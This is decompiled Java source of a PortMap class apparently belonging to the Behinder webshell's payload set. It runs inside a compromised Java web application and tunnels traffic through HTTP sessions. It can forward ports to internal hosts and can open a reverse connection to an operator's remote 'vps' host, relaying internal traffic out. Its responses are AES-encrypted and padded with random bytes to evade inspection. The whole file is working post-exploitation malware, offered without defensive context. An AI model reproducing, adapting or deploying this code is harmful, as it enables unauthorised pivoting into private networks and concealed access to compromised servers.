/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class PortMap
implements Runnable {
    public static String action;
    public static String targetIP;
    public static String targetPort;
    public static String socketHash;
    public static String remoteIP;
    public static String remotePort;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    String localKey;
    String remoteKey;
    String type;
    Object httpSession;

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block17: {
            HashMap<String, String> result;
            block16: {
                result = new HashMap<String, String>();
                this.fillContext(obj);
                String localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
                if (action.equals("createLocal")) {
                    this.createTunnel(localSessionKey);
                    break block16;
                }
                if (action.equals("read")) {
                    byte[] data = this.doRead(localSessionKey);
                    result.put("status", "success");
                    result.put("msg", PortMap.base64encode(data));
                    break block16;
                }
                if (action.equals("write")) {
                    this.doWrite(localSessionKey);
                    result.put("status", "success");
                    result.put("msg", "ok");
                    break block16;
                }
                if (action.equals("closeLocal")) {
                    this.closeLocal();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    break block16;
                }
                if (action.equals("createRemote")) {
                    new Thread(new PortMap(this.localKey, this.remoteKey, "create", this.Session)).start();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    break block16;
                }
                if (!action.equals("closeRemote")) break block16;
                this.sessionSetAttribute(this.Session, "remoteRunning", false);
                Enumeration attributeNames = this.sessionGetAttributeNames(this.Session);
                while (attributeNames.hasMoreElements()) {
                    String attrName = attributeNames.nextElement().toString();
                    if (!attrName.startsWith("remote")) continue;
                    this.sessionRemoveAttribute(this.Session, attrName);
                }
                result.put("status", "success");
                result.put("msg", "ok");
            }
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception e) {
                e.printStackTrace();
            }
            break block17;
            catch (Exception e) {
                try {
                    e.printStackTrace();
                    result.put("status", "fail");
                    result.put("msg", e.getMessage());
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception e2) {
                        e2.printStackTrace();
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
            }
        }
        return true;
    }

    private void createTunnel(String localSessionKey) throws Exception {
        String target = targetIP;
        int port = Integer.parseInt(targetPort);
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target, port));
        socketChannel.configureBlocking(false);
        this.sessionSetAttribute(this.Session, localSessionKey, socketChannel);
    }

    private byte[] doRead(String localSessionKey) throws Exception {
        SocketChannel socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, localSessionKey);
        if (socketChannel == null) {
            this.createTunnel(localSessionKey);
        }
        socketChannel.configureBlocking(false);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ByteBuffer buf = ByteBuffer.allocate(512);
        int length = socketChannel.read(buf);
        while (length > 0) {
            byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
            buf.clear();
            bos.write(data);
            length = socketChannel.read(buf);
        }
        if (length == -1) {
            socketChannel.close();
            this.createTunnel(localSessionKey);
        }
        return bos.toByteArray();
    }

    private void doWrite(String localSessionKey) throws Exception {
        SocketChannel socketChannel = (SocketChannel)this.sessionGetAttribute(this.Session, localSessionKey);
        if (socketChannel == null) {
            this.createTunnel(localSessionKey);
        }
        byte[] extraDataByte = this.base64decode(extraData);
        ByteBuffer buf = ByteBuffer.allocate(extraDataByte.length);
        buf.clear();
        buf.put(extraDataByte);
        buf.flip();
        while (buf.hasRemaining()) {
            socketChannel.write(buf);
        }
    }

    private void closeLocal() {
        Enumeration attributeNames = this.sessionGetAttributeNames(this.Session);
        while (attributeNames.hasMoreElements()) {
            String attrName = attributeNames.nextElement().toString();
            if (!attrName.startsWith("local_")) continue;
            this.sessionRemoveAttribute(this.Session, attrName);
        }
    }

    public PortMap(String localKey, String remoteKey, String type, Object session) {
        this.localKey = localKey;
        this.remoteKey = remoteKey;
        this.httpSession = session;
        this.type = type;
    }

    public PortMap() {
    }

    @Override
    public void run() {
        block18: {
            block19: {
                block17: {
                    if (!this.type.equals("create")) break block17;
                    this.sessionSetAttribute(this.httpSession, "remoteRunning", true);
                    while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                        try {
                            String target = targetIP;
                            int port = Integer.parseInt(targetPort);
                            String vps = remoteIP;
                            int vpsPort = Integer.parseInt(remotePort);
                            SocketChannel remoteSocketChannel = SocketChannel.open();
                            remoteSocketChannel.connect(new InetSocketAddress(vps, vpsPort));
                            String remoteKey = "remote_remote_" + remoteSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                            this.sessionSetAttribute(this.httpSession, remoteKey, remoteSocketChannel);
                            remoteSocketChannel.configureBlocking(true);
                            SocketChannel localSocketChannel = SocketChannel.open();
                            localSocketChannel.connect(new InetSocketAddress(target, port));
                            localSocketChannel.configureBlocking(true);
                            String localKey = "remote_local_" + localSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                            this.sessionSetAttribute(this.httpSession, localKey, localSocketChannel);
                            new Thread(new PortMap(localKey, remoteKey, "read", this.httpSession)).start();
                            new Thread(new PortMap(localKey, remoteKey, "write", this.httpSession)).start();
                        } catch (Exception e) {
                            try {
                                Thread.sleep(3000L);
                            } catch (InterruptedException interruptedException) {
                                interruptedException.printStackTrace();
                            }
                        }
                    }
                    break block18;
                }
                if (!this.type.equals("read")) break block19;
                while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                    try {
                        SocketChannel localSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.localKey);
                        SocketChannel remoteSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.remoteKey);
                        ByteBuffer buf = ByteBuffer.allocate(512);
                        int bytesRead = localSocketChannel.read(buf);
                        OutputStream so = remoteSocketChannel.socket().getOutputStream();
                        while (bytesRead > 0) {
                            so.write(buf.array(), 0, bytesRead);
                            so.flush();
                            buf.clear();
                            bytesRead = localSocketChannel.read(buf);
                        }
                        so.flush();
                        so.close();
                    } catch (IOException e) {
                        try {
                            Thread.sleep(10L);
                        } catch (Exception remoteSocketChannel) {}
                    }
                }
                break block18;
            }
            if (!this.type.equals("write")) break block18;
            while (((Boolean)this.sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel = (SocketChannel)this.sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf = ByteBuffer.allocate(512);
                    int bytesRead = remoteSocketChannel.read(buf);
                    OutputStream so = localSocketChannel.socket().getOutputStream();
                    while (bytesRead > 0) {
                        so.write(buf.array(), 0, bytesRead);
                        so.flush();
                        buf.clear();
                        bytesRead = remoteSocketChannel.read(buf);
                    }
                    so.flush();
                    so.close();
                } catch (IOException e) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception exception) {}
                }
            }
        }
    }

    private byte[] base64decode(String text) throws Exception {
        String version2 = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version2.compareTo("1.9") >= 0) {
                this.getClass();
                Class<?> Base642 = Class.forName("java.util.Base64");
                Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
                result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, text);
            } else {
                this.getClass();
                Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
                Object Decoder3 = Base643.newInstance();
                result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, text);
            }
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private void doOutPut(Object response, byte[] data) throws Exception {
        Object so = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
        Method write = so.getClass().getMethod("write", byte[].class);
        write.invoke(so, new Object[]{data});
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private static String base64encode(byte[] content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }
}

